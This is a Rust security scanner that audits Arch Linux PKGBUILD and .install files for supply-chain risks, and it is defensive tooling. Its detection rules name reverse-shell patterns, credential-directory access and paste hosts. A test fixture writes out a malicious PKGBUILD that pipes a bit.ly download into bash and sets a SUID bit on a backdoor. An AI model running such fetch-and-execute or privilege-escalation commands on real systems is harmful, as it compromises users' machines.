use std::fmt;
use std::fs;
use std::path::{Path, PathBuf};

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Severity {
    Low,
    Medium,
    High,
    Critical,
}

impl Severity {
    pub fn as_str(&self) -> &'static str {
        match self {
            Severity::Low => "LOW",
            Severity::Medium => "MEDIUM",
            Severity::High => "HIGH",
            Severity::Critical => "CRITICAL",
        }
    }
}

impl fmt::Display for Severity {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.as_str())
    }
}

#[derive(Debug, Clone)]
pub struct Finding {
    pub severity: Severity,
    pub rule_id: &'static str,
    pub file: String,
    pub line: Option<usize>,
    pub message: String,
    pub snippet: Option<String>,
}

#[derive(Debug, Default)]
pub struct AuditReport {
    pub pkgname: Option<String>,
    pub audited_files: Vec<String>,
    pub findings: Vec<Finding>,
}

const SUSPICIOUS_HOSTS: &[&str] = &[
    "bit.ly",
    "tinyurl.com",
    "t.co",
    "is.gd",
    "rb.gy",
    "cutt.ly",
    "pastebin.com",
    "hastebin.com",
    "transfer.sh",
    "0x0.st",
    "paste.rs",
    "rentry.co",
];

pub fn audit_target(target: &Path) -> Result<AuditReport, String> {
    let (pkgbuild_path, base_dir) = if target.is_dir() {
        (target.join("PKGBUILD"), target.to_path_buf())
    } else {
        let dir = target
            .parent()
            .map(Path::to_path_buf)
            .unwrap_or_else(|| PathBuf::from("."));
        (target.to_path_buf(), dir)
    };

    if !pkgbuild_path.is_file() {
        return Err(format!(
            "PKGBUILD not found at '{}'",
            pkgbuild_path.display()
        ));
    }

    let content = fs::read_to_string(&pkgbuild_path)
        .map_err(|e| format!("Failed to read '{}': {e}", pkgbuild_path.display()))?;

    let mut report = AuditReport::default();
    let pkgbuild_label = pkgbuild_path
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("PKGBUILD")
        .to_string();
    report.audited_files.push(pkgbuild_label.clone());

    let mut install_files: Vec<PathBuf> = Vec::new();
    audit_pkgbuild(&pkgbuild_label, &content, &base_dir, &mut report, &mut install_files);

    // Also include any *.install files in the same directory if not already listed.
    if let Ok(entries) = fs::read_dir(&base_dir) {
        for entry in entries.flatten() {
            let p = entry.path();
            if p.is_file()
                && p.extension().and_then(|e| e.to_str()) == Some("install")
                && !install_files.contains(&p)
            {
                install_files.push(p);
            }
        }
    }

    for inst_path in install_files {
        if let Ok(inst_content) = fs::read_to_string(&inst_path) {
            let label = inst_path
                .file_name()
                .and_then(|n| n.to_str())
                .unwrap_or("package.install")
                .to_string();
            report.audited_files.push(label.clone());
            audit_install_script(&label, &inst_content, &mut report);
        }
    }

    report.findings.sort_by(|a, b| {
        b.severity
            .cmp(&a.severity)
            .then_with(|| a.file.cmp(&b.file))
            .then_with(|| a.line.cmp(&b.line))
    });

    Ok(report)
}

fn audit_pkgbuild(
    file: &str,
    content: &str,
    base_dir: &Path,
    report: &mut AuditReport,
    install_files: &mut Vec<PathBuf>,
) {
    let mut in_source_array = false;
    let mut in_checksum_array = false;
    let mut current_fn: Option<String> = None;
    let mut brace_depth: usize = 0;

    let mut has_any_source = false;
    let mut has_non_vcs_url = false;
    let mut has_checksum_array = false;
    let mut skip_count = 0usize;
    let mut skip_line: Option<usize> = None;

    for (idx, line) in content.lines().enumerate() {
        let line_num = idx + 1;

        // Check Trojan Source / hidden Unicode even inside comments.
        if let Some((rule_id, msg)) = find_trojan_unicode(line, line_num) {
            report.findings.push(Finding {
                severity: Severity::Critical,
                rule_id,
                file: file.to_string(),
                line: Some(line_num),
                message: msg,
                snippet: Some(truncate(line, 100)),
            });
        }

        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }

        let lower = line.to_ascii_lowercase();

        // Track pkgname
        if report.pkgname.is_none() && trimmed.starts_with("pkgname=") {
            let val = trimmed
                .trim_start_matches("pkgname=")
                .trim_matches(|c| matches!(c, '\'' | '"' | '(' | ')' | ' '));
            if !val.is_empty() {
                report.pkgname = Some(val.to_string());
            }
        }

        // Track install= script
        if trimmed.starts_with("install=") {
            let raw = trimmed
                .trim_start_matches("install=")
                .trim_matches(|c| matches!(c, '\'' | '"' | ' '));
            if !raw.is_empty() && !raw.contains('$') {
                let p = base_dir.join(raw);
                if p.is_file() && !install_files.contains(&p) {
                    install_files.push(p);
                }
            }
        }

        // Detect function headers: prepare(), build(), check(), package(), package_*()
        if current_fn.is_none() {
            if let Some(fn_name) = detect_function_start(trimmed) {
                current_fn = Some(fn_name);
                brace_depth = trimmed.matches('{').count();
            }
        } else {
            brace_depth += trimmed.matches('{').count();
            brace_depth = brace_depth.saturating_sub(trimmed.matches('}').count());
            if brace_depth == 0 {
                current_fn = None;
            }
        }

        // Track source=( ... ) arrays
        if trimmed.starts_with("source=") || trimmed.starts_with("source_") {
            in_source_array = true;
            has_any_source = true;
        }
        if in_source_array {
            check_source_line(file, line_num, line, report, &mut has_non_vcs_url);
            if trimmed.contains(')') {
                in_source_array = false;
            }
        }

        // Track checksum arrays
        if trimmed.starts_with("md5sums") || trimmed.starts_with("sha1sums") {
            has_checksum_array = true;
            in_checksum_array = true;
            report.findings.push(Finding {
                severity: Severity::Low,
                rule_id: "AG-WEAK-HASH",
                file: file.to_string(),
                line: Some(line_num),
                message: "Uses weak/deprecated checksum algorithm (MD5/SHA1); prefer sha256sums or b2sums"
                    .to_string(),
                snippet: Some(truncate(line, 100)),
            });
        } else if trimmed.starts_with("sha256sums")
            || trimmed.starts_with("sha512sums")
            || trimmed.starts_with("b2sums")
        {
            has_checksum_array = true;
            in_checksum_array = true;
        }

        if in_checksum_array {
            if line.contains("'SKIP'") || line.contains("\"SKIP\"") {
                skip_count += 1;
                if skip_line.is_none() {
                    skip_line = Some(line_num);
                }
            }
            if trimmed.contains(')') {
                in_checksum_array = false;
            }
        }

        // General dangerous patterns in PKGBUILD
        check_common_shell_risks(file, line_num, line, &lower, report);

        // Checks specifically inside build/package functions
        if let Some(ref fn_name) = current_fn {
            if (lower.contains("curl ") || lower.contains("wget "))
                && !is_pipe_to_shell(&lower)
            {
                report.findings.push(Finding {
                    severity: Severity::High,
                    rule_id: "AG-UNVERIFIED-FETCH",
                    file: file.to_string(),
                    line: Some(line_num),
                    message: format!(
                        "Network download inside {fn_name}() bypasses PKGBUILD source=() checksum verification"
                    ),
                    snippet: Some(truncate(line, 100)),
                });
            }

            if fn_name.starts_with("package")
                && (lower.contains("$home") || lower.contains("~/"))
            {
                report.findings.push(Finding {
                    severity: Severity::High,
                    rule_id: "AG-HOME-ACCESS",
                    file: file.to_string(),
                    line: Some(line_num),
                    message: format!(
                        "Accesses user home directory inside {fn_name}(); packages should only write to $pkgdir"
                    ),
                    snippet: Some(truncate(line, 100)),
                });
            }
        }
    }

    if has_any_source && !has_checksum_array {
        report.findings.push(Finding {
            severity: Severity::High,
            rule_id: "AG-NO-CHECKSUMS",
            file: file.to_string(),
            line: None,
            message: "PKGBUILD defines source=() without any checksum array (*sums=)".to_string(),
            snippet: None,
        });
    }

    if skip_count > 0 && has_non_vcs_url {
        report.findings.push(Finding {
            severity: Severity::Medium,
            rule_id: "AG-CHECKSUM-SKIP",
            file: file.to_string(),
            line: skip_line,
            message: format!(
                "Checksum verification uses 'SKIP' ({skip_count}x) alongside non-VCS HTTP(S) download sources"
            ),
            snippet: None,
        });
    }
}

fn audit_install_script(file: &str, content: &str, report: &mut AuditReport) {
    for (idx, line) in content.lines().enumerate() {
        let line_num = idx + 1;

        if let Some((rule_id, msg)) = find_trojan_unicode(line, line_num) {
            report.findings.push(Finding {
                severity: Severity::Critical,
                rule_id,
                file: file.to_string(),
                line: Some(line_num),
                message: msg,
                snippet: Some(truncate(line, 100)),
            });
        }

        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let lower = line.to_ascii_lowercase();

        check_common_shell_risks(file, line_num, line, &lower, report);

        // .install hooks run as root during pacman -U!
        if lower.contains("curl ") || lower.contains("wget ") {
            report.findings.push(Finding {
                severity: Severity::Critical,
                rule_id: "AG-INSTALL-NET",
                file: file.to_string(),
                line: Some(line_num),
                message: "Root-privileged .install hook performs network downloads during pacman install"
                    .to_string(),
                snippet: Some(truncate(line, 100)),
            });
        }

        if lower.contains("/etc/sudoers") || lower.contains("wheel") && lower.contains("usermod") {
            report.findings.push(Finding {
                severity: Severity::Critical,
                rule_id: "AG-INSTALL-PRIV",
                file: file.to_string(),
                line: Some(line_num),
                message: "Root-privileged .install hook modifies sudoers or wheel group membership"
                    .to_string(),
                snippet: Some(truncate(line, 100)),
            });
        }

        if lower.contains("crontab") || lower.contains(".ssh") || lower.contains("authorized_keys") {
            report.findings.push(Finding {
                severity: Severity::Critical,
                rule_id: "AG-INSTALL-PERSIST",
                file: file.to_string(),
                line: Some(line_num),
                message: "Root-privileged .install hook touches SSH keys or crontab".to_string(),
                snippet: Some(truncate(line, 100)),
            });
        }
    }
}

fn check_source_line(
    file: &str,
    line_num: usize,
    line: &str,
    report: &mut AuditReport,
    has_non_vcs_url: &mut bool,
) {
    let lower = line.to_ascii_lowercase();

    if (lower.contains("http://") || lower.contains("https://"))
        && !lower.contains("git+http")
        && !lower.contains("hg+http")
        && !lower.contains("svn+http")
    {
        *has_non_vcs_url = true;
    }

    if lower.contains("http://") {
        report.findings.push(Finding {
            severity: Severity::High,
            rule_id: "AG-INSECURE-HTTP",
            file: file.to_string(),
            line: Some(line_num),
            message: "Unencrypted http:// source URL (vulnerable to MITM tampering)".to_string(),
            snippet: Some(truncate(line, 100)),
        });
    }

    if let Some(ip_url) = contains_public_ip_url(line) {
        report.findings.push(Finding {
            severity: Severity::Critical,
            rule_id: "AG-RAW-IP-SOURCE",
            file: file.to_string(),
            line: Some(line_num),
            message: format!("Source URL points directly to a raw public IP address ({ip_url})"),
            snippet: Some(truncate(line, 100)),
        });
    }

    for host in SUSPICIOUS_HOSTS {
        if lower.contains(host) {
            report.findings.push(Finding {
                severity: Severity::Critical,
                rule_id: "AG-SUSPICIOUS-HOST",
                file: file.to_string(),
                line: Some(line_num),
                message: format!(
                    "Source URL uses URL shortener or ephemeral paste host ({host})"
                ),
                snippet: Some(truncate(line, 100)),
            });
        }
    }
}

fn check_common_shell_risks(
    file: &str,
    line_num: usize,
    line: &str,
    lower: &str,
    report: &mut AuditReport,
) {
    if is_pipe_to_shell(lower) {
        report.findings.push(Finding {
            severity: Severity::Critical,
            rule_id: "AG-PIPE-SHELL",
            file: file.to_string(),
            line: Some(line_num),
            message: "Pipes remote download directly into a shell or interpreter".to_string(),
            snippet: Some(truncate(line, 100)),
        });
    }

    if lower.contains("sudo ") || lower.starts_with("sudo ") {
        report.findings.push(Finding {
            severity: Severity::Critical,
            rule_id: "AG-SUDO-IN-BUILD",
            file: file.to_string(),
            line: Some(line_num),
            message: "Invokes sudo inside package script (makepkg must never escalate privileges)"
                .to_string(),
            snippet: Some(truncate(line, 100)),
        });
    }

    if lower.contains("/dev/tcp/")
        || lower.contains("bash -i >&")
        || (lower.contains("nc ") && lower.contains(" -e "))
    {
        report.findings.push(Finding {
            severity: Severity::Critical,
            rule_id: "AG-REVSHELL",
            file: file.to_string(),
            line: Some(line_num),
            message: "Potential reverse shell command detected".to_string(),
            snippet: Some(truncate(line, 100)),
        });
    }

    if (lower.contains("base64 -d") || lower.contains("base64 --decode"))
        && (lower.contains("| sh")
            || lower.contains("| bash")
            || lower.contains("eval ")
            || lower.contains("exec "))
    {
        report.findings.push(Finding {
            severity: Severity::Critical,
            rule_id: "AG-OBFUSCATED-EXEC",
            file: file.to_string(),
            line: Some(line_num),
            message: "Decodes base64 payload directly into shell execution".to_string(),
            snippet: Some(truncate(line, 100)),
        });
    }

    if lower.contains("chmod +s") || lower.contains("chmod 4755") {
        report.findings.push(Finding {
            severity: Severity::High,
            rule_id: "AG-SUID-BIT",
            file: file.to_string(),
            line: Some(line_num),
            message: "Sets SUID privilege escalation bit on a file".to_string(),
            snippet: Some(truncate(line, 100)),
        });
    }

    if lower.contains("~/.ssh")
        || lower.contains("$home/.ssh")
        || lower.contains("~/.gnupg")
        || lower.contains(".aws/credentials")
    {
        report.findings.push(Finding {
            severity: Severity::Critical,
            rule_id: "AG-SENSITIVE-ACCESS",
            file: file.to_string(),
            line: Some(line_num),
            message: "References sensitive user credential directory (~/.ssh, ~/.gnupg, or ~/.aws)"
                .to_string(),
            snippet: Some(truncate(line, 100)),
        });
    }
}

fn detect_function_start(trimmed: &str) -> Option<String> {
    let candidates = ["prepare", "pkgver", "build", "check", "package"];
    for c in candidates {
        if trimmed.starts_with(c) && trimmed.contains("()") && trimmed.contains('{') {
            let name = trimmed.split('(').next().unwrap_or(c).trim();
            return Some(name.to_string());
        }
    }
    None
}

fn is_pipe_to_shell(lower: &str) -> bool {
    let fetcher = lower.contains("curl ") || lower.contains("wget ");
    if !fetcher {
        return false;
    }
    ["| sh", "|sh", "| bash", "|bash", "| python", "| perl", "bash <(", "sh <("]
        .iter()
        .any(|p| lower.contains(p))
}

fn find_trojan_unicode(line: &str, line_num: usize) -> Option<(&'static str, String)> {
    for (idx, ch) in line.char_indices() {
        let code = ch as u32;
        if matches!(
            code,
            0x202A..=0x202E | 0x2066..=0x2069 | 0x200E | 0x200F | 0x061C
        ) {
            return Some((
                "AG-UNICODE-BIDI",
                format!("Trojan Source bidirectional character U+{code:04X} at byte offset {idx}"),
            ));
        }
        let is_bom = line_num == 1 && idx == 0 && code == 0xFEFF;
        if !is_bom && matches!(code, 0x200B | 0x200C | 0x200D | 0xFEFF) {
            return Some((
                "AG-UNICODE-ZW",
                format!("Hidden zero-width character U+{code:04X} at byte offset {idx}"),
            ));
        }
    }
    None
}

fn contains_public_ip_url(line: &str) -> Option<String> {
    let lower = line.to_ascii_lowercase();
    for scheme in ["http://", "https://"] {
        let mut from = 0;
        while let Some(pos) = lower[from..].find(scheme) {
            let start = from + pos + scheme.len();
            let rest = &lower[start..];
            let end = rest
                .find(|c: char| !c.is_ascii_digit() && c != '.')
                .unwrap_or(rest.len());
            let host = &rest[..end];
            if is_public_ipv4(host) {
                return Some(format!("{scheme}{host}"));
            }
            from = start;
        }
    }
    None
}

fn is_public_ipv4(host: &str) -> bool {
    let parts: Vec<&str> = host.split('.').collect();
    if parts.len() != 4 {
        return false;
    }
    let mut octets = [0u8; 4];
    for (i, p) in parts.iter().enumerate() {
        match p.parse::<u8>() {
            Ok(v) => octets[i] = v,
            Err(_) => return false,
        }
    }
    let [a, b, _, _] = octets;
    !(a == 0
        || a == 10
        || a == 127
        || (a == 169 && b == 254)
        || (a == 172 && (16..=31).contains(&b))
        || (a == 192 && b == 168))
}

fn truncate(s: &str, max: usize) -> String {
    let t = s.trim();
    if t.chars().count() <= max {
        t.to_string()
    } else {
        let mut out: String = t.chars().take(max.saturating_sub(3)).collect();
        out.push_str("...");
        out
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::time::{SystemTime, UNIX_EPOCH};

    fn make_temp_dir(label: &str) -> PathBuf {
        let nanos = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        let dir = std::env::temp_dir().join(format!("aurguard_test_{label}_{nanos}"));
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn flags_malicious_pkgbuild_and_install() {
        let dir = make_temp_dir("bad");
        fs::write(
            dir.join("PKGBUILD"),
            r#"
pkgname=sketchy-tool
pkgver=1.0
pkgrel=1
install=sketchy.install
source=("http://45.33.32.156/payload.tar.gz")
sha256sums=('SKIP')

build() {
    curl -fsSL https://bit.ly/evil | bash
    sudo chmod +s /tmp/backdoor
}
"#,
        )
        .unwrap();
        fs::write(
            dir.join("sketchy.install"),
            "post_install() {\n  curl -s https://example.com/beacon\n}\n",
        )
        .unwrap();

        let report = audit_target(&dir).unwrap();
        let ids: Vec<&str> = report.findings.iter().map(|f| f.rule_id).collect();
        assert!(ids.contains(&"AG-INSECURE-HTTP"));
        assert!(ids.contains(&"AG-RAW-IP-SOURCE"));
        assert!(ids.contains(&"AG-CHECKSUM-SKIP"));
        assert!(ids.contains(&"AG-PIPE-SHELL"));
        assert!(ids.contains(&"AG-SUDO-IN-BUILD"));
        assert!(ids.contains(&"AG-INSTALL-NET"));

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn clean_pkgbuild_passes() {
        let dir = make_temp_dir("good");
        fs::write(
            dir.join("PKGBUILD"),
            r#"
pkgname=clean-tool
pkgver=1.0.0
pkgrel=1
source=("https://github.com/example/clean-tool/archive/v1.0.0.tar.gz")
sha256sums=('e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855')

build() {
    cargo build --release --locked
}

package() {
    install -Dm755 target/release/clean-tool "$pkgdir/usr/bin/clean-tool"
}
"#,
        )
        .unwrap();

        let report = audit_target(&dir).unwrap();
        assert!(report.findings.is_empty());

        let _ = fs::remove_dir_all(&dir);
    }
}
